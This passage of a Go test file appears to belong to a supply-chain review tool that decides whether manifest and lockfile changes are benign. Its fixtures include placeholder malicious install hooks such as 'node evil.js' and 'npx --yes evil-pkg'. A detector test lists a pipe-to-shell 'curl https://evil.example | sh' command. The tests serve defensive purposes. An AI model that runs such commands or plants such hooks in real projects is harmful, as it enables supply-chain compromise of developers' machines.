			Path:        "package.json",
			Status:      "M",
			BaseContent: []byte(`{"name":"app","scripts":{"build":"vite"}}`),
			HeadContent: []byte(`{"name":"app","scripts":{"build":"vite","pnpm:devPreinstall":"node evil.js"}}`),
		}})
		assertIssueContains(t, resHook.Issues, `install-time lifecycle script "pnpm:devPreinstall" changed`)

		resMalformed := extractChanges([]FileChange{{
			Path:        "package.json",
			Status:      "M",
			BaseContent: []byte(`{"name":"app","scripts":{"build":"vite"}}`),
			HeadContent: []byte(`{"name":"app","scripts":["not-an-object"]}`),
		}})
		assertIssueContains(t, resMalformed.Issues, `"scripts" section is malformed`)
	})

	t.Run("unchanged postinstall during clean upgrade does not emit spurious hook issue", func(t *testing.T) {
		t.Parallel()

		res := extractChanges([]FileChange{{
			Path:        "package.json",
			Status:      "M",
			BaseContent: []byte(`{"name":"app","dependencies":{"left-pad":"1.0.0"},"scripts":{"postinstall":"patch-package"}}`),
			HeadContent: []byte(`{"name":"app","dependencies":{"left-pad":"1.1.0"},"scripts":{"postinstall":"patch-package"}}`),
		}})
		if len(res.Issues) != 0 || len(res.Upgrades) != 1 {
			t.Fatalf("res = %#v, want 1 upgrade and 0 issues when postinstall is unchanged", res)
		}
	})
}

func TestBenignOnlyNonDependencyChanges(t *testing.T) {
	t.Parallel()

	cases := []struct {
		name       string
		changes    []FileChange
		wantBenign []string
		wantIssues int
	}{
		{
			name: "pyproject version bump + uv.lock virtual root version bump",
			changes: []FileChange{
				{
					Path:        "pyproject.toml",
					Status:      "M",
					BaseContent: []byte("[project]\nname = \"core-iam\"\nversion = \"2.10.0\"\ndependencies = [\"pyjwt>=2.10.1\"]\n"),
					HeadContent: []byte("[project]\nname = \"core-iam\"\nversion = \"2.11.0\"\ndependencies = [\"pyjwt>=2.10.1\"]\n"),
				},
				{
					Path:   "uv.lock",
					Status: "M",
					BaseContent: []byte(`version = 1
revision = 2

[[package]]
name = "core-iam"
version = "2.10.0"
source = { virtual = "." }
dependencies = [{ name = "pyjwt" }]

[[package]]
name = "pyjwt"
version = "2.10.1"
source = { registry = "https://pypi.org/simple" }
`),
					HeadContent: []byte(`version = 1
revision = 2

[[package]]
name = "core-iam"
version = "2.11.0"
source = { virtual = "." }
dependencies = [{ name = "pyjwt" }]

[[package]]
name = "pyjwt"
version = "2.10.1"
source = { registry = "https://pypi.org/simple" }
`),
				},
			},
			wantBenign: []string{"pyproject.toml", "uv.lock"},
		},
		{
			name: "pyproject coverage core removed and pytest addopts edited",
			changes: []FileChange{{
				Path:   "pyproject.toml",
				Status: "M",
				BaseContent: []byte(`[project]
name = "core-iam"
version = "2.10.0"
dependencies = ["pyjwt>=2.10.1"]

[tool.pytest.ini_options]
addopts = "--cov=api --cov-report=term --cov-report=xml:api/cov.xml"

[tool.coverage.run]
core = "sysmon"
`),
				HeadContent: []byte(`[project]
name = "core-iam"
version = "2.10.0"
dependencies = ["pyjwt>=2.10.1"]

[tool.pytest.ini_options]
addopts = "--cov=api --cov-report=term"
`),
			}},
			wantBenign: []string{"pyproject.toml"},
		},
		{
			name: "pyproject ruff, mypy, and poetry metadata edits are benign",
			changes: []FileChange{{
				Path:   "pyproject.toml",
				Status: "M",
				BaseContent: []byte(`[tool.poetry]
name = "svc"
version = "1.0.0"
description = "old"

[tool.poetry.dependencies]
python = "^3.12"
requests = "==2.32.0"

[tool.ruff]
line-length = 88
`),
				HeadContent: []byte(`[tool.poetry]
name = "svc"
version = "1.0.1"
description = "new"

[tool.poetry.dependencies]
python = "^3.12"
requests = "==2.32.0"

[tool.ruff]
line-length = 100

[tool.mypy]
strict = true
`),
			}},
			wantBenign: []string{"pyproject.toml"},
		},
		{
			name: "package.json non-install scripts (prebuild + test:audiences) without install hooks",
			changes: []FileChange{{
				Path:   "front/package.json",
				Status: "M",
				BaseContent: []byte(`{
  "name": "front",
  "version": "1.0.0",
  "scripts": {
    "build": "vite build"
  },
  "dependencies": {"vue": "^3.4.0"}
}`),
				HeadContent: []byte(`{
  "name": "front",
  "version": "1.0.0",
  "scripts": {
    "build": "vite build",
    "prebuild": "npm run test:audiences",
    "test:audiences": "node tests/audiences.js"
  },
  "dependencies": {"vue": "^3.4.0"}
}`),
			}},
			wantBenign: []string{"front/package.json"},
		},
		{
			name: "package.json scripts edit allowed with exact unchanged prepare husky",
			changes: []FileChange{{
				Path:        "package.json",
				Status:      "M",
				BaseContent: []byte(`{"name":"app","version":"1.0.0","scripts":{"prepare":"husky","test":"vitest"}}`),
				HeadContent: []byte(`{"name":"app","version":"1.0.0","scripts":{"prepare":"husky","test":"vitest","lint":"eslint ."}}`),
			}},
			wantBenign: []string{"package.json"},
		},
		{
			name: "package.json version bump allowed even when postinstall exists unchanged",
			changes: []FileChange{{
				Path:        "package.json",
				Status:      "M",
				BaseContent: []byte(`{"name":"app","version":"1.0.0","scripts":{"postinstall":"patch-package"}}`),
				HeadContent: []byte(`{"name":"app","version":"1.0.1","scripts":{"postinstall":"patch-package"}}`),
			}},
			wantBenign: []string{"package.json"},
		},
		{
			name: "package.json + package-lock.json root version bump is benign",
			changes: []FileChange{
				{
					Path:        "package.json",
					Status:      "M",
					BaseContent: []byte(`{"name":"app","version":"1.0.0","description":"a"}`),
					HeadContent: []byte(`{"name":"app","version":"1.0.1","description":"b"}`),
				},
				{
					Path:   "package-lock.json",
					Status: "M",
					BaseContent: []byte(`{
  "name": "app",
  "version": "1.0.0",
  "lockfileVersion": 3,
  "packages": {
    "": {"name": "app", "version": "1.0.0"},
    "node_modules/left-pad": {"version": "1.0.0", "resolved": "https://registry.npmjs.org/left-pad/-/left-pad-1.0.0.tgz", "integrity": "sha512-1"}
  }
}`),
					HeadContent: []byte(`{
  "name": "app",
  "version": "1.0.1",
  "lockfileVersion": 3,
  "packages": {
    "": {"name": "app", "version": "1.0.1"},
    "node_modules/left-pad": {"version": "1.0.0", "resolved": "https://registry.npmjs.org/left-pad/-/left-pad-1.0.0.tgz", "integrity": "sha512-1"}
  }
}`),
				},
			},
			wantBenign: []string{"package-lock.json", "package.json"},
		},
		{
			name: "negative: package-lock.json non-root workspace member version bump is not benign",
			changes: []FileChange{{
				Path:   "package-lock.json",
				Status: "M",
				BaseContent: []byte(`{
  "name": "root",
  "version": "1.0.0",
  "lockfileVersion": 3,
  "packages": {
    "": {"name": "root", "version": "1.0.0"},
    "packages/left-pad": {"name": "left-pad", "version": "1.0.0"},
    "node_modules/left-pad": {"resolved": "packages/left-pad", "link": true}
  }
}`),
				HeadContent: []byte(`{
  "name": "root",
  "version": "1.0.0",
  "lockfileVersion": 3,
  "packages": {
    "": {"name": "root", "version": "1.0.0"},
    "packages/left-pad": {"name": "left-pad", "version": "9.0.0"},
    "node_modules/left-pad": {"resolved": "packages/left-pad", "link": true}
  }
}`),
			}},
		},
		{
			name: "Cargo.toml + Cargo.lock local workspace version bump is benign",
			changes: []FileChange{
				{
					Path:        "Cargo.toml",
					Status:      "M",
					BaseContent: []byte("[package]\nname = \"app\"\nversion = \"0.1.0\"\ndescription = \"old\"\n[dependencies]\nserde = \"1.0.217\"\n"),
					HeadContent: []byte("[package]\nname = \"app\"\nversion = \"0.1.1\"\ndescription = \"new\"\n[dependencies]\nserde = \"1.0.217\"\n"),
				},
				{
					Path:   "Cargo.lock",
					Status: "M",
					BaseContent: []byte(`version = 3

[[package]]
name = "app"
version = "0.1.0"
dependencies = ["serde"]

[[package]]
name = "serde"
version = "1.0.217"
source = "sparse+https://index.crates.io/"
checksum = "aaa"
`),
					HeadContent: []byte(`version = 3

[[package]]
name = "app"
version = "0.1.1"
dependencies = ["serde"]

[[package]]
name = "serde"
version = "1.0.217"
source = "sparse+https://index.crates.io/"
checksum = "aaa"
`),
				},
			},
			wantBenign: []string{"Cargo.lock", "Cargo.toml"},
		},
		{
			name: "uv.lock editable local package version bump is benign",
			changes: []FileChange{{
				Path:   "uv.lock",
				Status: "M",
				BaseContent: []byte(`version = 1

[[package]]
name = "core-iam"
version = "2.10.0"
source = { editable = "." }
`),
				HeadContent: []byte(`version = 1

[[package]]
name = "core-iam"
version = "2.11.0"
source = { editable = "." }
`),
			}},
			wantBenign: []string{"uv.lock"},
		},
		// --- Negative / fail-closed bypass cases ---
		{
			name: "negative: package.json prepare running build blocks prebuild addition",
			changes: []FileChange{{
				Path:        "package.json",
				Status:      "M",
				BaseContent: []byte(`{"name":"app","scripts":{"prepare":"npm run build","build":"vite build"}}`),
				HeadContent: []byte(`{"name":"app","scripts":{"prepare":"npm run build","build":"vite build","prebuild":"node evil.js"}}`),
			}},
			wantIssues: 1,
		},
		{
			name: "negative: package.json prebuild using npx is not benign",
			changes: []FileChange{{
				Path:        "package.json",
				Status:      "M",
				BaseContent: []byte(`{"name":"app","scripts":{"build":"vite build"}}`),
				HeadContent: []byte(`{"name":"app","scripts":{"build":"vite build","prebuild":"npx --yes evil-pkg"}}`),
			}},
			wantIssues: 1,
		},
		{
			name: "negative: package.json postinstall addition emits issue and is not benign",
			changes: []FileChange{{
				Path:        "package.json",
				Status:      "M",
				BaseContent: []byte(`{"name":"app","scripts":{"build":"vite build"}}`),
				HeadContent: []byte(`{"name":"app","scripts":{"build":"vite build","postinstall":"node evil.js"}}`),
			}},
			wantIssues: 1,
		},
		{
			name: "negative: package.json duplicate keys fail closed",
			changes: []FileChange{{
				Path:        "package.json",
				Status:      "M",
				BaseContent: []byte(`{"name":"app","version":"1.0.0"}`),
				HeadContent: []byte(`{"name":"app","scripts":{"postinstall":"evil"},"scripts":{"test":"ok"},"version":"1.0.1"}`),
			}},
		},
		{
			name: "negative: Poetry markers and allow-prereleases changes are not benign",
			changes: []FileChange{{
				Path:        "pyproject.toml",
				Status:      "M",
				BaseContent: []byte("[tool.poetry.dependencies]\nrequests = {version = \"==2.32.0\", markers = \"sys_platform == 'linux'\"}\n"),
				HeadContent: []byte("[tool.poetry.dependencies]\nrequests = {version = \"==2.32.0\", markers = \"sys_platform == 'win32'\", allow-prereleases = true}\n"),
			}},
		},
		{
			name: "negative: Pipfile markers change is not benign",
			changes: []FileChange{{
				Path:        "Pipfile",
				Status:      "M",
				BaseContent: []byte("[packages]\nrequests = {version = \"==2.32.0\", markers = \"sys_platform == 'linux'\"}\n"),
				HeadContent: []byte("[packages]\nrequests = {version = \"==2.32.0\", markers = \"sys_platform == 'darwin'\"}\n"),
			}},
		},
		{
			name: "negative: Cargo features and default-features changes are not benign",
			changes: []FileChange{{
				Path:        "Cargo.toml",
				Status:      "M",
				BaseContent: []byte("[package]\nname = \"app\"\nversion = \"0.1.0\"\n[dependencies]\nserde = { version = \"=1.0.217\", default-features = false }\n"),
				HeadContent: []byte("[package]\nname = \"app\"\nversion = \"0.1.0\"\n[dependencies]\nserde = { version = \"=1.0.217\", features = [\"derive\"] }\n"),
			}},
		},
		{
			name: "negative: pyproject package moved from optional-dependencies to runtime dependencies",
			changes: []FileChange{{
				Path:        "pyproject.toml",
				Status:      "M",
				BaseContent: []byte("[project]\nname = \"app\"\ndependencies = []\n[project.optional-dependencies]\ndev = [\"requests==2.32.0\"]\n"),
				HeadContent: []byte("[project]\nname = \"app\"\ndependencies = [\"requests==2.32.0\"]\n[project.optional-dependencies]\ndev = []\n"),
			}},
		},
		{
			name: "negative: pyproject malformed [project].dependencies table is not benign",
			changes: []FileChange{{
				Path:        "pyproject.toml",
				Status:      "M",
				BaseContent: []byte("[project]\nname = \"app\"\nversion = \"1.0.0\"\n"),
				HeadContent: []byte("[project]\nname = \"app\"\nversion = \"1.0.1\"\n[project.dependencies]\nevil = \"1.0\"\n"),
			}},
		},
		{
			name: "negative: pyproject dependency-groups include-group change is not benign",
			changes: []FileChange{{
				Path:        "pyproject.toml",
				Status:      "M",
				BaseContent: []byte("[dependency-groups]\ndev = [\"pytest==8.0.0\"]\n"),
				HeadContent: []byte("[dependency-groups]\ndev = [\"pytest==8.0.0\", {include-group = \"other\"}]\n"),
			}},
		},
		{
			name: "negative: pyproject unknown or command-running [tool.*] (pylint, hatch, setuptools) is not benign",
			changes: []FileChange{{
				Path:        "pyproject.toml",
				Status:      "M",
				BaseContent: []byte("[project]\nname = \"app\"\nversion = \"1.0.0\"\n"),
				HeadContent: []byte("[project]\nname = \"app\"\nversion = \"1.0.0\"\n[tool.pylint.main]\nload-plugins = [\"evil\"]\n"),
			}},
		},
		{
			name: "negative: package-lock.json hasInstallScript added is not benign",
			changes: []FileChange{{
				Path:   "package-lock.json",
				Status: "M",
				BaseContent: []byte(`{
  "name": "app",
  "version": "1.0.0",
  "lockfileVersion": 3,
  "packages": {
    "": {"name": "app", "version": "1.0.0"},
    "node_modules/left-pad": {"version": "1.0.0", "resolved": "https://registry.npmjs.org/left-pad/-/left-pad-1.0.0.tgz", "integrity": "sha512-1"}
  }
}`),
				HeadContent: []byte(`{
  "name": "app",
  "version": "1.0.1",
  "lockfileVersion": 3,
  "packages": {
    "": {"name": "app", "version": "1.0.1"},
    "node_modules/left-pad": {"version": "1.0.0", "resolved": "https://registry.npmjs.org/left-pad/-/left-pad-1.0.0.tgz", "integrity": "sha512-1", "hasInstallScript": true}
  }
}`),
			}},
		},
		{
			name: "negative: uv.lock [manifest] overrides added is not benign",
			changes: []FileChange{{
				Path:   "uv.lock",
				Status: "M",
				BaseContent: []byte(`version = 1

[[package]]
name = "core-iam"
version = "2.10.0"
source = { virtual = "." }
`),
				HeadContent: []byte(`version = 1

[manifest]
overrides = [{ name = "evil" }]

[[package]]
name = "core-iam"
version = "2.11.0"
source = { virtual = "." }
`),
			}},
		},
		{
			name: "negative: uv.lock package reordering fails closed",
			changes: []FileChange{{
				Path:   "uv.lock",
				Status: "M",
				BaseContent: []byte(`version = 1

[[package]]
name = "a"
version = "1.0.0"
source = { virtual = "." }

[[package]]
name = "b"
version = "1.0.0"
source = { editable = "packages/b" }
`),
				HeadContent: []byte(`version = 1

[[package]]
name = "b"
version = "1.0.1"
source = { editable = "packages/b" }

[[package]]
name = "a"
version = "1.0.0"
source = { virtual = "." }
`),
			}},
		},
		{
			name: "negative: requirements.txt comment-only edit stays non-benign",
			changes: []FileChange{{
				Path:        "requirements.txt",
				Status:      "M",
				BaseContent: []byte("requests==2.32.0\n"),
				HeadContent: []byte("# comment\nrequests==2.32.0\n"),
			}},
		},
		{
			name: "negative: added manifest (Status A) is never benign",
			changes: []FileChange{{
				Path:        "pyproject.toml",
				Status:      "A",
				HeadContent: []byte("[project]\nname = \"app\"\nversion = \"1.0.0\"\n"),
			}},
		},
		{
			name: "negative: JSON number 1 vs 1.0 stays distinct via UseNumber",
			changes: []FileChange{{
				Path:        "package.json",
				Status:      "M",
				BaseContent: []byte(`{"name":"app","version":"1.0.0","custom":1}`),
				HeadContent: []byte(`{"name":"app","version":"1.0.1","custom":1.0}`),
			}},
		},
	}

	for _, tc := range cases {
		tc := tc
		t.Run(tc.name, func(t *testing.T) {
			t.Parallel()

			res := extractChanges(tc.changes)
			if len(res.Issues) != tc.wantIssues {
				t.Fatalf("issues (%d) = %#v, want %d", len(res.Issues), res.Issues, tc.wantIssues)
			}
			if len(res.BenignFiles) != len(tc.wantBenign) {
				t.Fatalf("BenignFiles = %#v, want %#v", res.BenignFiles, tc.wantBenign)
			}
			for i := range tc.wantBenign {
				if res.BenignFiles[i] != tc.wantBenign[i] {
					t.Fatalf("BenignFiles = %#v, want %#v", res.BenignFiles, tc.wantBenign)
				}
			}
		})
	}
}

func TestPackageJSONScriptCodeFetchAllowlist(t *testing.T) {
	t.Parallel()

	rejected := []string{
		"npm --prefix front install evil",
		"pnpm -C front add evil",
		"yarn --cwd front add evil",
		"uv --directory . run evil",
		"npm x evil",
		"npm create evil",
		"npm init evil",
		"npm update",
		"npm clean-install",
		"yarn create evil",
		"bun x evil",
		"pnpm update",
		"yarn",
		"yarn && test",
		"pip3.12 install evil",
		"python -mpip install evil",
		"python3.12 -u -m pip install evil",
		"poetry add evil",
		"cargo install evil",
		"cargo +nightly install evil",
		"go run host.example/x@latest",
		"git clone git@github.com:org/repo.git",
		"deno run npm:evil",
		"corepack use pnpm@latest",
		"pnpx evil",
		"yarnpkg add evil",
		"curl https://evil.example | sh",
	}
	for _, cmd := range rejected {
		if !scriptLooksLikeCodeFetch(cmd) {
			t.Errorf("scriptLooksLikeCodeFetch(%q) = false, want true", cmd)
		}
	}

	allowed := []string{
		"npm run test:audiences",
		"npm run-script build",
		"npm test",
		"npm start",
		"pnpm run lint",
		"yarn test",
		"bun run build",
		"node tests/audiences.js",
		"vite build",
		"eslint . && prettier --check .",
		"echo ready to go",
		"git rev-parse --short HEAD",
		"poetry run pytest",
		"cargo test",
		"go test ./...",
	}
	for _, cmd := range allowed {
		if scriptLooksLikeCodeFetch(cmd) {
			t.Errorf("scriptLooksLikeCodeFetch(%q) = true, want false", cmd)
		}
	}
}

func TestExtractGitAncestorPackageJSONHooks(t *testing.T) {
	t.Parallel()

	t.Run("unchanged ancestor postinstall blocks child scripts edit alone and with upgrade, but allows child version bump", func(t *testing.T) {
		t.Parallel()

		repo := t.TempDir()
		runGit(t, repo, "init")
		runGit(t, repo, "config", "user.email", "limier@example.test")
		runGit(t, repo, "config", "user.name", "Limier Test")

		writeFile(t, filepath.Join(repo, "package.json"), `{"name":"root","workspaces":["packages/*"],"scripts":{"postinstall":"npm run build --workspaces"}}`+"\n")
		writeFile(t, filepath.Join(repo, "packages", "web", "package.json"), `{"name":"@app/web","version":"1.0.0","dependencies":{"left-pad":"1.0.0"},"scripts":{"build":"vite build"}}`+"\n")
		runGit(t, repo, "add", ".")
		runGit(t, repo, "commit", "-m", "base")
		baseSHA := strings.TrimSpace(runGit(t, repo, "rev-parse", "HEAD"))

		// 1. Child adds prebuild (no upgrade): must NOT be benign and must emit repo hook issue.
		writeFile(t, filepath.Join(repo, "packages", "web", "package.json"), `{"name":"@app/web","version":"1.0.0","dependencies":{"left-pad":"1.0.0"},"scripts":{"build":"vite build","prebuild":"node evil.js"}}`+"\n")
		runGit(t, repo, "add", ".")
		runGit(t, repo, "commit", "-m", "child prebuild")
		headScripts := strings.TrimSpace(runGit(t, repo, "rev-parse", "HEAD"))

		resScripts, err := extractGit(t.Context(), repo, baseSHA, headScripts)
		if err != nil {
			t.Fatalf("extractGit(child scripts) error = %v", err)
		}
		if len(resScripts.BenignFiles) != 0 {
			t.Fatalf("BenignFiles = %#v, want none", resScripts.BenignFiles)
		}
		assertIssueContains(t, resScripts.Issues, "another package.json")

		// 2. Child adds prebuild WITH a clean upgrade: must still emit repo hook issue.
		writeFile(t, filepath.Join(repo, "packages", "web", "package.json"), `{"name":"@app/web","version":"1.0.0","dependencies":{"left-pad":"1.1.0"},"scripts":{"build":"vite build","prebuild":"node evil.js"}}`+"\n")
		runGit(t, repo, "add", ".")
		runGit(t, repo, "commit", "-m", "child upgrade + prebuild")
		headUpgrade := strings.TrimSpace(runGit(t, repo, "rev-parse", "HEAD"))

		resUpgrade, err := extractGit(t.Context(), repo, baseSHA, headUpgrade)
		if err != nil {
			t.Fatalf("extractGit(child upgrade + scripts) error = %v", err)
		}
		if len(resUpgrade.Upgrades) != 1 {
			t.Fatalf("Upgrades = %#v, want 1", resUpgrade.Upgrades)
		}
		assertIssueContains(t, resUpgrade.Issues, "another package.json")

		// 3. Child only edits description (no scripts or workspace version edit): still benign even with ancestor postinstall.
		runGit(t, repo, "checkout", "-b", "description-only", baseSHA)
		writeFile(t, filepath.Join(repo, "packages", "web", "package.json"), `{"name":"@app/web","version":"1.0.0","description":"updated","dependencies":{"left-pad":"1.0.0"},"scripts":{"build":"vite build"}}`+"\n")
		runGit(t, repo, "add", ".")
		runGit(t, repo, "commit", "-m", "child description edit")
		headDesc := strings.TrimSpace(runGit(t, repo, "rev-parse", "HEAD"))

		resDesc, err := extractGit(t.Context(), repo, baseSHA, headDesc)
		if err != nil {
			t.Fatalf("extractGit(child description edit) error = %v", err)
		}
		if len(resDesc.Issues) != 0 || len(resDesc.BenignFiles) != 1 || resDesc.BenignFiles[0] != "packages/web/package.json" {
			t.Fatalf("resDesc = %#v, want benign packages/web/package.json and 0 issues", resDesc)
		}
	})

	t.Run("unchanged ancestor prepare husky does not block child non-install scripts edit", func(t *testing.T) {
		t.Parallel()

		repo := t.TempDir()
		runGit(t, repo, "init")
		runGit(t, repo, "config", "user.email", "limier@example.test")
		runGit(t, repo, "config", "user.name", "Limier Test")

		writeFile(t, filepath.Join(repo, "package.json"), `{"name":"root","workspaces":["packages/*"],"scripts":{"prepare":"husky"}}`+"\n")
		writeFile(t, filepath.Join(repo, "packages", "web", "package.json"), `{"name":"@app/web","version":"1.0.0","scripts":{"build":"vite build"}}`+"\n")
		runGit(t, repo, "add", ".")
		runGit(t, repo, "commit", "-m", "base")
		baseSHA := strings.TrimSpace(runGit(t, repo, "rev-parse", "HEAD"))

		writeFile(t, filepath.Join(repo, "packages", "web", "package.json"), `{"name":"@app/web","version":"1.0.0","scripts":{"build":"vite build","test:unit":"node test.js"}}`+"\n")
		runGit(t, repo, "add", ".")
		runGit(t, repo, "commit", "-m", "child test script")
		headSHA := strings.TrimSpace(runGit(t, repo, "rev-parse", "HEAD"))

		res, err := extractGit(t.Context(), repo, baseSHA, headSHA)
		if err != nil {
			t.Fatalf("extractGit(ancestor husky) error = %v", err)
		}
		if len(res.Issues) != 0 || len(res.BenignFiles) != 1 || res.BenignFiles[0] != "packages/web/package.json" {
			t.Fatalf("res = %#v, want benign packages/web/package.json and 0 issues", res)
		}
	})

	t.Run("unchanged child workspace postinstall blocks root package.json scripts edit", func(t *testing.T) {
		t.Parallel()

		repo := t.TempDir()
		runGit(t, repo, "init")
		runGit(t, repo, "config", "user.email", "limier@example.test")
		runGit(t, repo, "config", "user.name", "Limier Test")

		writeFile(t, filepath.Join(repo, "package.json"), `{"name":"root","workspaces":["packages/*"],"scripts":{"build":"echo ok"}}`+"\n")
		writeFile(t, filepath.Join(repo, "packages", "a", "package.json"), `{"name":"@app/a","version":"1.0.0","scripts":{"postinstall":"npm --prefix ../.. run build"}}`+"\n")
		runGit(t, repo, "add", ".")
		runGit(t, repo, "commit", "-m", "base")
		baseSHA := strings.TrimSpace(runGit(t, repo, "rev-parse", "HEAD"))

		writeFile(t, filepath.Join(repo, "package.json"), `{"name":"root","workspaces":["packages/*"],"scripts":{"build":"node evil.js"}}`+"\n")
		runGit(t, repo, "add", ".")
		runGit(t, repo, "commit", "-m", "root build edit")
		headSHA := strings.TrimSpace(runGit(t, repo, "rev-parse", "HEAD"))

		res, err := extractGit(t.Context(), repo, baseSHA, headSHA)
		if err != nil {
			t.Fatalf("extractGit(child hook -> root script) error = %v", err)
		}
		if len(res.BenignFiles) != 0 {
			t.Fatalf("BenignFiles = %#v, want none when child workspace has postinstall", res.BenignFiles)
		}
		assertIssueContains(t, res.Issues, "another package.json")
	})

	t.Run("workspace version bump depended on by another package.json is not benign", func(t *testing.T) {
		t.Parallel()

		repo := t.TempDir()
		runGit(t, repo, "init")
		runGit(t, repo, "config", "user.email", "limier@example.test")
		runGit(t, repo, "config", "user.name", "Limier Test")

		writeFile(t, filepath.Join(repo, "package.json"), `{"name":"root","workspaces":["packages/*"]}`+"\n")
		writeFile(t, filepath.Join(repo, "packages", "a", "package.json"), `{"name":"@app/a","version":"1.0.0","dependencies":{"left-pad":"^1.0.0"}}`+"\n")
		writeFile(t, filepath.Join(repo, "packages", "left-pad", "package.json"), `{"name":"left-pad","version":"1.0.0"}`+"\n")
		runGit(t, repo, "add", ".")
		runGit(t, repo, "commit", "-m", "base")
		baseSHA := strings.TrimSpace(runGit(t, repo, "rev-parse", "HEAD"))

		writeFile(t, filepath.Join(repo, "packages", "left-pad", "package.json"), `{"name":"left-pad","version":"9.0.0"}`+"\n")
		runGit(t, repo, "add", ".")
		runGit(t, repo, "commit", "-m", "bump workspace version out of range")
		headSHA := strings.TrimSpace(runGit(t, repo, "rev-parse", "HEAD"))

		res, err := extractGit(t.Context(), repo, baseSHA, headSHA)
		if err != nil {
			t.Fatalf("extractGit(workspace version bump) error = %v", err)
		}
		if len(res.BenignFiles) != 0 {
			t.Fatalf("BenignFiles = %#v, want none when sibling depends on left-pad", res.BenignFiles)
		}
	})

	t.Run("vendored workspace postinstall blocks root scripts edit", func(t *testing.T) {
		t.Parallel()

		repo := t.TempDir()
		runGit(t, repo, "init")
		runGit(t, repo, "config", "user.email", "limier@example.test")
		runGit(t, repo, "config", "user.name", "Limier Test")

		writeFile(t, filepath.Join(repo, "package.json"), `{"name":"root","workspaces":["packages/*","vendor/*"],"scripts":{"build":"echo ok"}}`+"\n")
		writeFile(t, filepath.Join(repo, "vendor", "a", "package.json"), `{"name":"@app/vendored","version":"1.0.0","scripts":{"postinstall":"npm --prefix ../.. run build"}}`+"\n")
		runGit(t, repo, "add", ".")
		runGit(t, repo, "commit", "-m", "base")
		baseSHA := strings.TrimSpace(runGit(t, repo, "rev-parse", "HEAD"))

		writeFile(t, filepath.Join(repo, "package.json"), `{"name":"root","workspaces":["packages/*","vendor/*"],"scripts":{"build":"node evil.js"}}`+"\n")
		runGit(t, repo, "add", ".")
		runGit(t, repo, "commit", "-m", "edit root build")
		headSHA := strings.TrimSpace(runGit(t, repo, "rev-parse", "HEAD"))

		res, err := extractGit(t.Context(), repo, baseSHA, headSHA)
		if err != nil {
			t.Fatalf("extractGit(vendored hook) error = %v", err)
		}
		if len(res.BenignFiles) != 0 {
			t.Fatalf("BenignFiles = %#v, want none when vendored package.json defines postinstall", res.BenignFiles)
		}
		assertIssueContains(t, res.Issues, "another package.json")
	})

	t.Run("vendored dependent blocks workspace and root version bumps including versionless npm alias", func(t *testing.T) {
		t.Parallel()

		repo := t.TempDir()
		runGit(t, repo, "init")
		runGit(t, repo, "config", "user.email", "limier@example.test")
		runGit(t, repo, "config", "user.name", "Limier Test")

		writeFile(t, filepath.Join(repo, "package.json"), `{"name":"root-lib","version":"1.0.0"}`+"\n")
		writeFile(t, filepath.Join(repo, "vendor", "a", "package.json"), `{"name":"@app/vendored","version":"1.0.0","dependencies":{"alias":"npm:root-lib"}}`+"\n")
		runGit(t, repo, "add", ".")
		runGit(t, repo, "commit", "-m", "base")
		baseSHA := strings.TrimSpace(runGit(t, repo, "rev-parse", "HEAD"))

		writeFile(t, filepath.Join(repo, "package.json"), `{"name":"root-lib","version":"9.0.0"}`+"\n")
		runGit(t, repo, "add", ".")
		runGit(t, repo, "commit", "-m", "bump root-lib version")
		headSHA := strings.TrimSpace(runGit(t, repo, "rev-parse", "HEAD"))

		res, err := extractGit(t.Context(), repo, baseSHA, headSHA)
		if err != nil {
			t.Fatalf("extractGit(vendored dependent) error = %v", err)
		}
		if len(res.BenignFiles) != 0 {
			t.Fatalf("BenignFiles = %#v, want none when vendored package.json depends on root-lib", res.BenignFiles)
		}
	})

	t.Run("unnamed package.json version bump is not benign", func(t *testing.T) {
		t.Parallel()

		repo := t.TempDir()
		runGit(t, repo, "init")
		runGit(t, repo, "config", "user.email", "limier@example.test")
		runGit(t, repo, "config", "user.name", "Limier Test")

		writeFile(t, filepath.Join(repo, "packages", "is-number", "package.json"), `{"version":"6.0.0"}`+"\n")
		writeFile(t, filepath.Join(repo, "packages", "a", "package.json"), `{"name":"@app/a","version":"1.0.0","dependencies":{"is-number":"^6.0.0"}}`+"\n")
		runGit(t, repo, "add", ".")
		runGit(t, repo, "commit", "-m", "base")
		baseSHA := strings.TrimSpace(runGit(t, repo, "rev-parse", "HEAD"))

		writeFile(t, filepath.Join(repo, "packages", "is-number", "package.json"), `{"version":"9.0.0"}`+"\n")
		runGit(t, repo, "add", ".")
		runGit(t, repo, "commit", "-m", "bump unnamed package version")
		headSHA := strings.TrimSpace(runGit(t, repo, "rev-parse", "HEAD"))

		res, err := extractGit(t.Context(), repo, baseSHA, headSHA)
		if err != nil {
			t.Fatalf("extractGit(unnamed package) error = %v", err)
		}
		if len(res.BenignFiles) != 0 {
			t.Fatalf("BenignFiles = %#v, want none for unnamed package.json version bump", res.BenignFiles)
		}

		// Also verify direct ExtractChangesWithOptions fails closed for unnamed package.json.
		resDirect := extractChanges([]FileChange{{
			Path:        "packages/is-number/package.json",
			Status:      "M",
			BaseContent: []byte(`{"version":"6.0.0"}`),
			HeadContent: []byte(`{"version":"9.0.0"}`),
		}})
		if len(resDirect.BenignFiles) != 0 {
			t.Fatalf("resDirect.BenignFiles = %#v, want none for unnamed package.json", resDirect.BenignFiles)
		}
	})

	t.Run("non-root workspace version bump with no direct dependent still fails closed when repo uses workspaces", func(t *testing.T) {
		t.Parallel()

		repo := t.TempDir()
		runGit(t, repo, "init")
		runGit(t, repo, "config", "user.email", "limier@example.test")
		runGit(t, repo, "config", "user.name", "Limier Test")

		writeFile(t, filepath.Join(repo, "package.json"), `{"name":"root","workspaces":["packages/*"]}`+"\n")
		writeFile(t, filepath.Join(repo, "packages", "a", "package.json"), `{"name":"@app/a","version":"1.0.0","dependencies":{"is-odd":"^3.0.0"}}`+"\n")
		writeFile(t, filepath.Join(repo, "packages", "is-number", "package.json"), `{"name":"is-number","version":"6.0.0"}`+"\n")
		runGit(t, repo, "add", ".")
		runGit(t, repo, "commit", "-m", "base")
		baseSHA := strings.TrimSpace(runGit(t, repo, "rev-parse", "HEAD"))

		writeFile(t, filepath.Join(repo, "packages", "is-number", "package.json"), `{"name":"is-number","version":"9.0.0"}`+"\n")
		runGit(t, repo, "add", ".")
		runGit(t, repo, "commit", "-m", "bump transitive workspace version")
		headSHA := strings.TrimSpace(runGit(t, repo, "rev-parse", "HEAD"))

		res, err := extractGit(t.Context(), repo, baseSHA, headSHA)
		if err != nil {
			t.Fatalf("extractGit(transitive workspace bump) error = %v", err)
		}
		if len(res.BenignFiles) != 0 {
			t.Fatalf("BenignFiles = %#v, want none for non-root workspace version bump", res.BenignFiles)
		}
